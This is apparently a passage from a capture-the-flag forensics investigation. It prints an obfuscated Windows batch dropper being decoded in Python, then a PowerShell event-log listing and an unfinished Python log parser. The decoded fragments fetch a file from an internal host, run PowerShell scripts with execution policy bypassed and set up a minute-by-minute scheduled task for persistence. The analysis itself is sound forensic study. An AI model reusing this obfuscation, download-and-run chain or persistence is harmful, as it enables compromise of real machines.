1,1%%LzKV:~29,1%%LzKV:~50,1%"%LzKV:~46,1%%LzKV:~7,1%%LzKV:~50,1%%LzKV:~46,1%%LzKV:~50,1%%LzKV:~44,1%%h\xc3\xb6nb\xc3\xc3%%LzKV:~2,1%%R\xa7dD\xc3\xb2\xae%%LzKV:~61,1%,%LzKV:~50,1%%LzKV:~33,1%%LzKV:~21,1%%LzKV:~28,1%%LzKV:~50,1%%LzKV:~59,1%%LzKV:~56,1%%LzKV:~14,1%%LzKV:~21,1%%LzKV:~17,1%%LzKV:~56,1%%LzKV:~50,1%%LzKV:~17,1%%LzKV:~33,1%%LzKV:~50,1%%LzKV:~38,1%%LzKV:~27,1%%LzKV:~48,1%%LzKV:~60,1%%LzKV:~56,1%."\r\n\r\n%LzKV:~4,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~50,1%%LzKV:~62,1%.%LzKV:~54,1%%LzKV:~38,1%%LzKV:~15,1%\r\n%LzKV:~4,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~50,1%%LzKV:~48,1%%LzKV:~17,1%%LzKV:~48,1%%LzKV:~61,1%%LzKV:~44,1%%LzKV:~25,1%%LzKV:~21,1%%LzKV:~13,1%%LzKV:~56,1%%\xa8\x84ko\xbb\xc3\xc3%%LzKV:~51,1%%LzKV:~38,1%%LzKV:~61,1%%LzKV:~21,1%%\xa7IzXO\xc3\xb3%%LzKV:~63,1%%LzKV:~56,1%%LzKV:~38,1%%LzKV:~51,1%.%LzKV:~42,1%%LzKV:~54,1%%LzKV:~13,1%\r\n%LzKV:~4,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~50,1%%LzKV:~61,1%%LzKV:~21,1%%LzKV:~63,1%%LzKV:~17,1%%LzKV:~48,1%%LzKV:~27,1%.%LzKV:~62,1%%LzKV:~2,1%%LzKV:~54,1%\r\n%LzKV:~4,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~50,1%%LzKV:~23,1%:\\Windows\\system32\\Tasks\\whoisthebaba\r\n%LzKV:~51,1%%LzKV:~2,1%%LzKV:~17,1%%LzKV:~56,1%%LzKV:~21,1%%LzKV:~28,1%%LzKV:~51,1%%LzKV:~50,1%/%LzKV:~51,1%%LzKV:~50,1%%LzKV:~3,1%%LzKV:~24,1%%LzKV:~24,1%%LzKV:~50,1%/%LzKV:~61,1%%LzKV:~21,1%%LzKV:~59,1%%LzKV:~63,1%%LzKV:~56,1%%LzKV:~48,1%%LzKV:~49,1%%LzKV:~50,1%>%LzKV:~61,1%%LzKV:~28,1%%LzKV:~27,1%\r\n%LzKV:~4,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~50,1%%LzKV:~23,1%:\\Downloads\r\n%LzKV:~14,1%%LzKV:~17,1%%LzKV:~4,1%%LzKV:~50,1%/%LzKV:~14,1%%LzKV:~50,1%"%LzKV:~54,1%%LzKV:~21,1%%LzKV:~44,1%%LzKV:~56,1%%LzKV:~63,1%%LzKV:~38,1%%LzKV:~25,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~27,1%%LzKV:~50,1%-%LzKV:~8,1%%LzKV:~55,1%%LzKV:~1,1%%LzKV:~50,1%-%LzKV:~41,1%%LzKV:~1,1%%LzKV:~50,1%%LzKV:~11,1%%LzKV:~33,1%%LzKV:~54,1%%LzKV:~48,1%%M\x87\xc3\xc3\x9c\xc3\xc3%%LzKV:~38,1%%LzKV:~38,1%%LzKV:~50,1%%LzKV:~23,1%:\\Windows\\Temp\\Eventlogs.ps1"\r\n%LzKV:~4,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~50,1%%LzKV:~23,1%:\\Windows\\Temp\\Eventlogs.ps1\r\n'
>>> print(a.decode('latin1'))
ÿþ&@cls&@set "¹ÃXVÃ=MU@7cq4nGzJI8EwBRmCrsQYdxpTZWbfOgu5yA6VlKNh2eDo10FkHaXS3tv i9jLP"
%¹ÃXVÃ:~2,1%%¹ÃXVÃ:~20,1%%¹ÃXVÃ:~44,1%%¹ÃXVÃ:~56,1%%¹ÃXVÃ:~58,1%"
£%¹ÃXVÃ:~51,1%¥=%¹ÃXVÃ:~13,1%%¹ÃXVÃ:~18,1%%¹ÃXVÃ:~49,1%%¹ÃXVÃ:~24,1%%¹ÃXVÃ:~61,1%%¹ÃXVÃ:~44,1%%k¤ÃgHiÃ%%¹ÃXVÃ:~5,1%%¹ÃXVÃ:~33,1%%¹ÃXVÃ:~6,1%%¹ÃXVÃ:~51,1%%¹ÃXVÃ:~39,1%%¹ÃXVÃ:~42,1%%¹ÃXVÃ:~36,1%%¹ÃXVÃ:~38,1%%¹ÃXVÃ:~54,1%%¹ÃXVÃ:~29,1%%¹ÃXVÃ:~22,1%%ÃÃÃIÃRz%%¹ÃXVÃ:~48,1%%¹ÃXVÃ:~23,1%%¹ÃXVÃ:~32,1%%¹ÃXVÃ:~58,1%%¹ÃXVÃ:~30,1%%¹ÃXVÃ:~16,1%%¹ÃXVÃ:~40,1%%¹ÃXVÃ:~15,1%%¹ÃXVÃ:~25,1%%¹ÃXVÃ:~57,1%%¹ÃXVÃ:~27,1%%¹ÃXVÃ:~7,1%%¹ÃXVÃ:~63,1%%¹ÃXVÃ:~46,1%%¹ÃXVÃ:~41,1%%¹ÃXVÃ:~21,1%%¹ÃXVÃ:~11,1%%¹ÃXVÃ:~52,1%%¹ÃXVÃ:~60,1%%¹ÃXVÃ:~2,1%%¹ÃXVÃ:~47,1%%¹ÃXVÃ:~4,1%%¹ÃXVÃ:~59,1%%¹ÃXVÃ:~14,1%%¹ÃXVÃ:~3,1%%¹ÃXVÃ:~53,1%%¹ÃXVÃ:~45,1%%¹ÃXVÃ:~17,1%%¹ÃXVÃ:~19,1%%¹ÃXVÃ:~31,1%%¹ÃXVÃ:~26,1%%¹ÃXVÃ:~56,1%%¹ÃXVÃ:~43,1%%¹ÃXVÃ:~12,1%%¹ÃXVÃ:~9,1%%¹ÃXVÃ:~34,1%%¹ÃXVÃ:~20,1%%¹ÃXVÃ:~55,1%%¹ÃXVÃ:~50,1%%¹ÃXVÃ:~28,1%%¹ÃXVÃ:~10,1%%¹ÃXVÃ:~8,1%%¹ÃXVÃ:~1,1%%¹ÃXVÃ:~0,1%%¹ÃXVÃ:~62,1%%¹ÃXVÃ:~35,1%%¹ÃXVÃ:~37,1%"
%
£H¥:~36,1%%
£H¥:~53,1%%
£H¥:~5,1%%
£H¥:~48,1%%
£H¥:~20,1%"¯ÃÃ±%
£H¥:~46,1%=%
£H¥:~19,1%%
£H¥:~43,1%%
£H¥:~21,1%%
£H¥:~27,1%%
£H¥:~52,1%%
£H¥:~33,1%%
£H¥:~23,1%%
£H¥:~1,1%%
£H¥:~46,1%%
£H¥:~10,1%%
£H¥:~32,1%%
£H¥:~62,1%%
£H¥:~35,1%%
£H¥:~17,1%%
£H¥:~54,1%%
£H¥:~0,1%%
£H¥:~34,1%%
£H¥:~50,1%%
£H¥:~60,1%%
£H¥:~37,1%%
£H¥:~29,1%%
£H¥:~12,1%%
£H¥:~9,1%%
£H¥:~49,1%%
£H¥:~26,1%%
£H¥:~28,1%%
£H¥:~40,1%%
£H¥:~39,1%%
£H¥:~31,1%%
£H¥:~58,1%%
£H¥:~5,1%%
£H¥:~47,1%%
£H¥:~16,1%%
£H¥:~8,1%%
£H¥:~25,1%%
£H¥:~63,1%%
£H¥:~6,1%%
£H¥:~4,1%%
£H¥:~14,1%%
£H¥:~38,1%%
£H¥:~59,1%%
£H¥:~61,1%%
£H¥:~36,1%%
£H¥:~2,1%%
£H¥:~20,1%%
£H¥:~57,1%%
£H¥:~55,1%%
£H¥:~41,1%%R¡¢FQW¹%%
£H¥:~44,1%%
£H¥:~56,1%%
£H¥:~51,1%%
£H¥:~22,1%%
£H¥:~3,1%%
£H¥:~15,1%%
£H¥:~7,1%%
£H¥:~45,1%%
£H¥:~24,1%%
£H¥:~53,1%%
£H¥:~48,1%%
£H¥:~18,1%%
£H¥:~13,1%%
£H¥:~30,1%%
£H¥:~11,1%%
£H¥:~42,1%"
%¯ÃÃ±O:~42,1%%¯ÃÃ±O:~57,1%%¯ÃÃ±O:~30,1%%¯ÃÃ±O:~58,1%%¯ÃÃ±O:~44,1%"%¯ÃÃ±O:~39,1%%¯ÃÃ±O:~45,1%%¯ÃÃ±O:~61,1%%¯ÃÃ±O:~10,1%=%¯ÃÃ±O:~58,1%%¯ÃÃ±O:~39,1%%¯ÃÃ±O:~18,1%%¯ÃÃ±O:~0,1%%¯ÃÃ±O:~15,1%%¯ÃÃ±O:~11,1%%¯ÃÃ±O:~9,1%%¯ÃÃ±O:~42,1%%¯ÃÃ±O:~32,1%%¯ÃÃ±O:~23,1%%¯ÃÃ±O:~14,1%%¯ÃÃ±O:~60,1%%¯ÃÃ±O:~52,1%%uÃÃÃPNE%%¯ÃÃ±O:~8,1%%¯ÃÃ±O:~38,1%%pEÃnÃak%%¯ÃÃ±O:~10,1%%¯ÃÃ±O:~7,1%%¯ÃÃ±O:~24,1%%¯ÃÃ±O:~62,1%%¯ÃÃ±O:~61,1%%¯ÃÃ±O:~36,1%%¯ÃÃ±O:~59,1%%¯ÃÃ±O:~31,1%%¯ÃÃ±O:~1,1%%ÃÃYyÃ%%¯ÃÃ±O:~57,1%%¯ÃÃ±O:~21,1%%G­ºQ¢WÃ%%¯ÃÃ±O:~63,1%%¯ÃÃ±O:~4,1%%¯ÃÃ±O:~33,1%%¯ÃÃ±O:~2,1%%¯ÃÃ±O:~17,1%%¯ÃÃ±O:~3,1%%§L£gÃÃQ%%¯ÃÃ±O:~22,1%%¯ÃÃ±O:~51,1%%¯ÃÃ±O:~28,1%%¯ÃÃ±O:~56,1%%¯ÃÃ±O:~50,1%%¯ÃÃ±O:~35,1%%¯ÃÃ±O:~16,1%%¯ÃÃ±O:~19,1%%¯ÃÃ±O:~49,1%%Ã­Ã±mÃÃ%%¯ÃÃ±O:~20,1%%¯ÃÃ±O:~54,1%%¯ÃÃ±O:~46,1%%¯ÃÃ±O:~53,1%%¯ÃÃ±O:~5,1%%¯ÃÃ±O:~55,1%%¯ÃÃ±O:~25,1%%¯ÃÃ±O:~26,1%%¯ÃÃ±O:~37,1%%Ãl­AyÃ%%¯ÃÃ±O:~43,1%%¯ÃÃ±O:~29,1%%¯ÃÃ±O:~13,1%%¯ÃÃ±O:~44,1%%¯ÃÃ±O:~6,1%%¯ÃÃ±O:~40,1%%¯ÃÃ±O:~30,1%%¯ÃÃ±O:~27,1%%¯ÃÃ±O:~34,1%%¯ÃÃ±O:~12,1%%¯ÃÃ±O:~48,1%%¯ÃÃ±O:~47,1%%¯ÃÃ±O:~41,1%%¯ÃÃ±O:~45,1%"
%cJoQ:~7,1%%Ã±»G£Ã_%%cJoQ:~24,1%%cJoQ:~56,1%%cJoQ:~0,1%%cJoQ:~53,1%"%cJoQ:~33,1%¨Ã=%cJoQ:~37,1%%cJoQ:~40,1%%cJoQ:~52,1%%ÃaÃÃÃ¢­%%cJoQ:~39,1%%cJoQ:~56,1%%cJoQ:~47,1%%cJoQ:~14,1%%«O§­ÃxZ%%cJoQ:~62,1%%cJoQ:~46,1%%cJoQ:~10,1%%cJoQ:~15,1%%cJoQ:~59,1%%ÃAGkÃ¹Ã%%cJoQ:~20,1%%ÃÃehÃ©%%cJoQ:~29,1%%cJoQ:~48,1%%cJoQ:~17,1%% ÃÃNux¢%%cJoQ:~31,1%%cJoQ:~55,1%%cJoQ:~24,1%%cJoQ:~60,1%%cJoQ:~23,1%%cJoQ:~49,1%%cJoQ:~2,1%%cJoQ:~3,1%%cJoQ:~53,1%%cJoQ:~58,1%%cJoQ:~54,1%%cJoQ:~9,1%%cJoQ:~63,1%%cJoQ:~4,1%%cJoQ:~25,1%%cJoQ:~45,1%%cJoQ:~36,1%%cJoQ:~6,1%%cJoQ:~12,1%%cJoQ:~30,1%%cJoQ:~22,1%%cJoQ:~11,1%%cJoQ:~50,1%%cJoQ:~38,1%%cJoQ:~51,1%%cJoQ:~19,1%%cJoQ:~5,1%%cJoQ:~13,1%%cJoQ:~18,1%%cJoQ:~61,1%%cJoQ:~57,1%%cJoQ:~43,1%%cJoQ:~21,1%%cJoQ:~8,1%%cJoQ:~44,1%%ÃoOb¨F»%%cJoQ:~34,1%%cJoQ:~1,1%%cJoQ:~32,1%%cJoQ:~28,1%%cJoQ:~35,1%%cJoQ:~42,1%%cJoQ:~26,1%%cJoQ:~0,1%%cJoQ:~33,1%%cJoQ:~7,1%%cJoQ:~27,1%%cJoQ:~16,1%%cJoQ:~41,1%"
%R¨Ã:~60,1%%R¨Ã:~18,1%%R¨Ã:~4,1%%R¨Ã:~58,1%%R¨Ã:~24,1%"%R¨Ã:~7,1%%R¨Ã:~32,1%%R¨Ã:~26,1%%R¨Ã:~37,1%=%R¨Ã:~34,1%%R¨Ã:~63,1%%R¨Ã:~46,1%%R¨Ã:~27,1%%mKÃ_uz®%%R¨Ã:~48,1%%R¨Ã:~0,1%%R¨Ã:~59,1%%R¨Ã:~13,1%%R¨Ã:~51,1%%R¨Ã:~17,1%%R¨Ã:~16,1%%R¨Ã:~55,1%%R¨Ã:~36,1%%R¨Ã:~23,1%%R¨Ã:~52,1%%R¨Ã:~3,1%%R¨Ã:~35,1%%R¨Ã:~19,1%%R¨Ã:~37,1%%R¨Ã:~26,1%%R¨Ã:~60,1%%R¨Ã:~41,1%%R¨Ã:~1,1%%R¨Ã:~62,1%%R¨Ã:~2,1%%R¨Ã:~44,1%%R¨Ã:~12,1%%R¨Ã:~33,1%%R¨Ã:~56,1%%R¨Ã:~22,1%%R¨Ã:~61,1%%R¨Ã:~45,1%%ÃAÃÃrx%%R¨Ã:~40,1%%R¨Ã:~42,1%%R¨Ã:~10,1%% kÃW§
                             Ã%%R¨Ã:~9,1%%R¨Ã:~20,1%%R¨Ã:~49,1%%R¨Ã:~18,1%%R¨Ã:~53,1%%R¨Ã:~38,1%%R¨Ã:~29,1%%R¨Ã:~21,1%%R¨Ã:~57,1%%UÃ¤³§£R%%R¨Ã:~14,1%%R¨Ã:~11,1%%R¨Ã:~31,1%%R¨Ã:~30,1%%R¨Ã:~39,1%%R¨Ã:~47,1%%R¨Ã:~24,1%%R¨Ã:~58,1%%R¨Ã:~54,1%%R¨Ã:~6,1%%R¨Ã:~25,1%%R¨Ã:~43,1%%R¨Ã:~4,1%%R¨Ã:~7,1%%R¨Ã:~28,1%%R¨Ã:~50,1%%R¨Ã:~15,1%%R¨Ã:~5,1%%R¨Ã:~32,1%%R¨Ã:~8,1%"
%LzKV:~6,1%%ÃÃk±¡At%%LzKV:~41,1%%LzKV:~29,1%%LzKV:~50,1%"%LzKV:~8,1%%LzKV:~21,1%%LzKV:~50,1%%LzKV:~44,1%%LzKV:~21,1%%LzKV:~63,1%%LzKV:~63,1%%LzKV:~2,1%%LzKV:~56,1%%LzKV:~38,1%%LzKV:~50,1%%LzKV:~17,1%%LzKV:~48,1%%LzKV:~51,1%%LzKV:~56,1%.%LzKV:~50,1%%LzKV:~37,1%%c»ÃCÃÃp%%LzKV:~21,1%%LzKV:~28,1%%LzKV:~50,1%%LzKV:~42,1%%LzKV:~28,1%%LzKV:~38,1%%LzKV:~51,1%%LzKV:~50,1%%LzKV:~13,1%%LzKV:~21,1%%LzKV:~51,1%%LzKV:~50,1%%LzKV:~25,1%%LzKV:~48,1%%LzKV:~14,1%%LzKV:~49,1%%LzKV:~56,1%%LzKV:~4,1%"
%LzKV:~14,1%%LzKV:~4,1%%LzKV:~50,1%%LzKV:~23,1%%ÃÃuS¬MÃ%:\Windows\Temp

%LzKV:~59,1%%LzKV:~2,1%%kÃ®MFÃ²%%LzKV:~51,1%%LzKV:~38,1%%LzKV:~48,1%%LzKV:~4,1%%LzKV:~17,1%%LzKV:~2,1%%LzKV:~61,1%%LzKV:~50,1%/%LzKV:~51,1%%LzKV:~63,1%%LzKV:~48,1%%LzKV:~61,1%%LzKV:~38,1%%LzKV:~7,1%%LzKV:~56,1%%LzKV:~63,1%%LzKV:~50,1%%LzKV:~8,1%%LzKV:~21,1%%LzKV:~51,1%%LzKV:~25,1%%LzKV:~2,1%%LzKV:~61,1%%LzKV:~13,1%%LzKV:~50,1%/%LzKV:~4,1%%LzKV:~21,1%%LzKV:~44,1%%LzKV:~61,1%%LzKV:~27,1%%LzKV:~21,1%%LzKV:~48,1%%LzKV:~4,1%%LzKV:~50,1%/%LzKV:~54,1%%LzKV:~63,1%%LzKV:~2,1%%LzKV:~21,1%%LzKV:~63,1%%LzKV:~2,1%%LzKV:~51,1%%LzKV:~33,1%%LzKV:~50,1%%LzKV:~61,1%%LzKV:~21,1%%LzKV:~63,1%%LzKV:~17,1%%LzKV:~48,1%%LzKV:~27,1%%LzKV:~50,1%%LzKV:~25,1%%LzKV:~51,1%%LzKV:~51,1%%LzKV:~54,1%://172.18.35.10:8000/amanwhogetsnorest.jpg%LzKV:~50,1%%LzKV:~23,1%:\Windows\Temp\amanwhogetsnorest.jpg

%LzKV:~14,1%%LzKV:~56,1%%LzKV:~63,1%%LzKV:~51,1%%LzKV:~28,1%%LzKV:~51,1%%LzKV:~2,1%%LzKV:~27,1%%LzKV:~50,1%-%LzKV:~4,1%%LzKV:~56,1%%LzKV:~14,1%%LzKV:~21,1%%LzKV:~4,1%%LzKV:~56,1%%LzKV:~50,1%%LzKV:~48,1%%LzKV:~17,1%%LzKV:~48,1%%Ãl¹oC©W%%LzKV:~61,1%%LzKV:~44,1%%LzKV:~25,1%%LzKV:~21,1%%LzKV:~13,1%%LzKV:~56,1%%LzKV:~51,1%%LzKV:~38,1%%LzKV:~61,1%%LzKV:~21,1%%LzKV:~63,1%%LzKV:~56,1%%LzKV:~38,1%%LzKV:~51,1%.%LzKV:~42,1%%LzKV:~54,1%%LzKV:~13,1%%LzKV:~50,1%%LzKV:~61,1%%LzKV:~21,1%%LzKV:~63,1%%LzKV:~17,1%%LzKV:~48,1%%LzKV:~27,1%.%LzKV:~62,1%%LzKV:~2,1%%LzKV:~54,1%%ÃsCTw%%LzKV:~50,1%>%LzKV:~61,1%%LzKV:~28,1%%LzKV:~27,1%
%LzKV:~56,1%%T«ÃVGhÃ%%LzKV:~14,1%%LzKV:~25,1%%LzKV:~21,1%%LzKV:~50,1%%LzKV:~32,1%%LzKV:~56,1%%LzKV:~51,1%-%LzKV:~23,1%%LzKV:~25,1%%LzKV:~2,1%%LzKV:~27,1%%oÃ¼ºzÃÃ%%LzKV:~4,1%%LzKV:~46,1%%LzKV:~51,1%%LzKV:~56,1%%LzKV:~17,1%%LzKV:~50,1%-%LzKV:~1,1%%LzKV:~48,1%%LzKV:~51,1%%LzKV:~25,1%%LzKV:~50,1%"%LzKV:~23,1%:\Windows\Temp"%LzKV:~50,1%^-%LzKV:~40,1%%LzKV:~2,1%%LzKV:~27,1%%Ã¼SfÃÃ%%LzKV:~51,1%%LzKV:~56,1%%LzKV:~63,1%%LzKV:~50,1%^*.%LzKV:~62,1%%LzKV:~2,1%%LzKV:~54,1%%LzKV:~50,1%^|%LzKV:~50,1%%LzKV:~41,1%%LzKV:~0,1%%LzKV:~54,1%%LzKV:~48,1%%LzKV:~61,1%%LzKV:~4,1%-%LzKV:~47,1%%LzKV:~63,1%%LzKV:~14,1%%LzKV:~25,1%%LzKV:~2,1%%LzKV:~60,1%%LzKV:~56,1%%LzKV:~50,1%-%LzKV:~36,1%%LzKV:~56,1%%ÃsXFÃE%%LzKV:~38,1%%LzKV:~51,1%%LzKV:~2,1%%LzKV:~61,1%%LzKV:~48,1%%LzKV:~51,1%%LzKV:~2,1%%LzKV:~21,1%%LzKV:~61,1%%LzKV:~1,1%%LzKV:~48,1%%LzKV:~51,1%%LzKV:~25,1%%LzKV:~50,1%"%LzKV:~23,1%:\Windows\Temp"%LzKV:~50,1%^-%LzKV:~40,1%%LzKV:~21,1%%LzKV:~63,1%%LzKV:~14,1%%LzKV:~56,1%%LzKV:~50,1%>%LzKV:~50,1%%LzKV:~23,1%:\Windows\Temp\z.ps1
%LzKV:~14,1%%LzKV:~17,1%%LzKV:~4,1%%LzKV:~50,1%/%LzKV:~14,1%%LzKV:~50,1%"%LzKV:~54,1%%LzKV:~21,1%%LzKV:~44,1%%LzKV:~56,1%%LzKV:~63,1%%LzKV:~38,1%%LzKV:~25,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~27,1%%LzKV:~50,1%-%LzKV:~8,1%%LzKV:~55,1%%LzKV:~1,1%%LzKV:~50,1%-%LzKV:~41,1%%LzKV:~1,1%%LzKV:~50,1%%LzKV:~11,1%%LzKV:~33,1%%LzKV:~54,1%%LzKV:~48,1%%LzKV:~38,1%%LzKV:~38,1%%LzKV:~50,1%%LzKV:~23,1%:\Windows\Temp\z.ps1"

%LzKV:~38,1%%LzKV:~14,1%%LzKV:~25,1%%LzKV:~51,1%%LzKV:~48,1%%LzKV:~38,1%%LzKV:~49,1%%LzKV:~38,1%%LzKV:~50,1%/%LzKV:~14,1%%LzKV:~63,1%%LzKV:~56,1%%LzKV:~48,1%%LzKV:~51,1%%LzKV:~56,1%%LzKV:~50,1%/%LzKV:~38,1%%LzKV:~14,1%%LzKV:~50,1%%LzKV:~17,1%%LzKV:~2,1%%LzKV:~61,1%%JaÃÃÃq%%LzKV:~28,1%%LzKV:~51,1%%LzKV:~56,1%%LzKV:~50,1%/%LzKV:~17,1%%LzKV:~21,1%%LzKV:~50,1%%LzKV:~35,1%%LzKV:~50,1%/%LzKV:~51,1%%LzKV:~61,1%%LzKV:~50,1%"%LzKV:~44,1%%LzKV:~25,1%%LzKV:~21,1%%LzKV:~2,1%%LzKV:~38,1%%LzKV:~51,1%%LzKV:~25,1%%LzKV:~56,1%%LzKV:~59,1%%LzKV:~48,1%%LzKV:~59,1%%LzKV:~48,1%"%LzKV:~50,1%/%LzKV:~51,1%%LzKV:~63,1%%LzKV:~50,1%%LzKV:~23,1%:\Windows\Temp\run.bat%LzKV:~50,1%/%LzKV:~6,1%%LzKV:~57,1%%LzKV:~50,1%%LzKV:~39,1%%LzKV:~46,1%%LzKV:~32,1%%LzKV:~39,1%%rªCÃIÃU%%LzKV:~41,1%%LzKV:~53,1%%LzKV:~12,1%
%LzKV:~6,1%%LzKV:~41,1%%LzKV:~29,1%%LzKV:~50,1%"%LzKV:~46,1%%LzKV:~7,1%%LzKV:~50,1%%LzKV:~46,1%%LzKV:~50,1%%LzKV:~44,1%%hÃ¶nbÃÃ%%LzKV:~2,1%%R§dDÃ²®%%LzKV:~61,1%,%LzKV:~50,1%%LzKV:~33,1%%LzKV:~21,1%%LzKV:~28,1%%LzKV:~50,1%%LzKV:~59,1%%LzKV:~56,1%%LzKV:~14,1%%LzKV:~21,1%%LzKV:~17,1%%LzKV:~56,1%%LzKV:~50,1%%LzKV:~17,1%%LzKV:~33,1%%LzKV:~50,1%%LzKV:~38,1%%LzKV:~27,1%%LzKV:~48,1%%LzKV:~60,1%%LzKV:~56,1%."

%LzKV:~4,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~50,1%%LzKV:~62,1%.%LzKV:~54,1%%LzKV:~38,1%%LzKV:~15,1%
%LzKV:~4,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~50,1%%LzKV:~48,1%%LzKV:~17,1%%LzKV:~48,1%%LzKV:~61,1%%LzKV:~44,1%%LzKV:~25,1%%LzKV:~21,1%%LzKV:~13,1%%LzKV:~56,1%%¨
                                                                                                                                                             ko»ÃÃ%%LzKV:~51,1%%LzKV:~38,1%%LzKV:~61,1%%LzKV:~21,1%%§IzXOÃ³%%LzKV:~63,1%%LzKV:~56,1%%LzKV:~38,1%%LzKV:~51,1%.%LzKV:~42,1%%LzKV:~54,1%%LzKV:~13,1%
%LzKV:~4,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~50,1%%LzKV:~61,1%%LzKV:~21,1%%LzKV:~63,1%%LzKV:~17,1%%LzKV:~48,1%%LzKV:~27,1%.%LzKV:~62,1%%LzKV:~2,1%%LzKV:~54,1%
%LzKV:~4,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~50,1%%LzKV:~23,1%:\Windows\system32\Tasks\whoisthebaba
%LzKV:~51,1%%LzKV:~2,1%%LzKV:~17,1%%LzKV:~56,1%%LzKV:~21,1%%LzKV:~28,1%%LzKV:~51,1%%LzKV:~50,1%/%LzKV:~51,1%%LzKV:~50,1%%LzKV:~3,1%%LzKV:~24,1%%LzKV:~24,1%%LzKV:~50,1%/%LzKV:~61,1%%LzKV:~21,1%%LzKV:~59,1%%LzKV:~63,1%%LzKV:~56,1%%LzKV:~48,1%%LzKV:~49,1%%LzKV:~50,1%>%LzKV:~61,1%%LzKV:~28,1%%LzKV:~27,1%
%LzKV:~4,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~50,1%%LzKV:~23,1%:\Downloads
%LzKV:~14,1%%LzKV:~17,1%%LzKV:~4,1%%LzKV:~50,1%/%LzKV:~14,1%%LzKV:~50,1%"%LzKV:~54,1%%LzKV:~21,1%%LzKV:~44,1%%LzKV:~56,1%%LzKV:~63,1%%LzKV:~38,1%%LzKV:~25,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~27,1%%LzKV:~50,1%-%LzKV:~8,1%%LzKV:~55,1%%LzKV:~1,1%%LzKV:~50,1%-%LzKV:~41,1%%LzKV:~1,1%%LzKV:~50,1%%LzKV:~11,1%%LzKV:~33,1%%LzKV:~54,1%%LzKV:~48,1%%MÃÃÃÃ%%LzKV:~38,1%%LzKV:~38,1%%LzKV:~50,1%%LzKV:~23,1%:\Windows\Temp\Eventlogs.ps1"
%LzKV:~4,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~50,1%%LzKV:~23,1%:\Windows\Temp\Eventlogs.ps1

>>> exit()

C:\Users\Administrator\Downloads\ctf>
```

```
PS E:\C\Windows\System32\winevt\logs> Get-WinEvent -Path .\Microsoft-Windows-PowerShell%4Operational.evtx


   ProviderName: Microsoft-Windows-PowerShell

TimeCreated                      Id LevelDisplayName Message
-----------                      -- ---------------- -------
2/3/2024 1:04:00 PM           40962 Information      PowerShell console is ready for user input
2/3/2024 1:04:00 PM           53504 Information      Windows PowerShell has started an IPC listening thread on process: 10468 in AppDomain: DefaultAppDomain.
2/3/2024 1:04:00 PM           40961 Information      PowerShell console is starting up
2/3/2024 1:02:52 PM           40962 Information      PowerShell console is ready for user input
2/3/2024 1:02:52 PM           53504 Information      Windows PowerShell has started an IPC listening thread on process: 4036 in AppDomain: DefaultAppDomain.
2/3/2024 1:02:52 PM           40961 Information      PowerShell console is starting up
2/2/2024 11:43:00 PM          40962 Information      PowerShell console is ready for user input
2/2/2024 11:43:00 PM          53504 Information      Windows PowerShell has started an IPC listening thread on process: 6924 in AppDomain: DefaultAppDomain.
2/2/2024 11:43:00 PM          40961 Information      PowerShell console is starting up
2/2/2024 11:40:00 PM          40962 Information      PowerShell console is ready for user input
2/2/2024 11:40:00 PM          53504 Information      Windows PowerShell has started an IPC listening thread on process: 8544 in AppDomain: DefaultAppDomain.
2/2/2024 11:40:00 PM          40961 Information      PowerShell console is starting up
2/2/2024 11:39:30 PM           4100 Warning          Error Message = <!DOCTYPE HTML>...
2/2/2024 11:38:00 PM          40962 Information      PowerShell console is ready for user input
2/2/2024 11:38:00 PM          53504 Information      Windows PowerShell has started an IPC listening thread on process: 5916 in AppDomain: DefaultAppDomain.
2/2/2024 11:38:00 PM          40961 Information      PowerShell console is starting up
2/2/2024 11:37:01 PM          40962 Information      PowerShell console is ready for user input
2/2/2024 11:37:01 PM          53504 Information      Windows PowerShell has started an IPC listening thread on process: 1476 in AppDomain: DefaultAppDomain.
2/2/2024 11:37:01 PM          40961 Information      PowerShell console is starting up
2/2/2024 11:35:36 PM          40962 Information      PowerShell console is ready for user input
2/2/2024 11:35:36 PM          53504 Information      Windows PowerShell has started an IPC listening thread on process: 9544 in AppDomain: DefaultAppDomain.
2/2/2024 11:35:36 PM          40961 Information      PowerShell console is starting up
2/2/2024 11:34:39 PM           4103 Information      CommandInvocation(Add-Type): "Add-Type"...
2/2/2024 11:34:39 PM           4103 Information      CommandInvocation(Add-Type): "Add-Type"...
2/2/2024 11:34:37 PM          40962 Information      PowerShell console is ready for user input
2/2/2024 11:34:37 PM          53504 Information      Windows PowerShell has started an IPC listening thread on process: 9564 in AppDomain: DefaultAppDomain.
2/2/2024 11:34:37 PM          40961 Information      PowerShell console is starting up
2/2/2024 11:32:11 PM          40962 Information      PowerShell console is ready for user input
2/2/2024 11:32:03 PM          53504 Information      Windows PowerShell has started an IPC listening thread on process: 11152 in AppDomain: DefaultAppDomain.
2/2/2024 11:31:59 PM          40961 Information      PowerShell console is starting up
12/14/2023 4:42:33 PM         40962 Information      PowerShell console is ready for user input
12/14/2023 4:42:33 PM         53504 Information      Windows PowerShell has started an IPC listening thread on process: 3620 in AppDomain: DefaultAppDomain.
12/14/2023 4:42:33 PM         40961 Information      PowerShell console is starting up
12/14/2023 4:42:31 PM         40962 Information      PowerShell console is ready for user input
12/14/2023 4:42:31 PM         53504 Information      Windows PowerShell has started an IPC listening thread on process: 4648 in AppDomain: DefaultAppDomain.
12/14/2023 4:42:31 PM         40961 Information      PowerShell console is starting up


PS E:\C\Windows\System32\winevt\logs>
```

```python
from xml.etree.ElementTree import parse

ns = {'evt': 'http://schemas.microsoft.com/win/2004/08/events/event'}

tree = parse("powershell_events.xml")
root = tree.getroot()

for event in root.findall('evt:Event', ns):
    system = event.find('evt:System', ns)
    event_id = system.find('evt:EventID', ns).text
    level = system.find('evt:Level', ns).text
    time_created = system.find('evt:TimeCreated', ns).attrib['SystemTime']
    computer_name = system.find('evt:Computer', ns).text
    event_data = event.find('evt:EventData', ns)
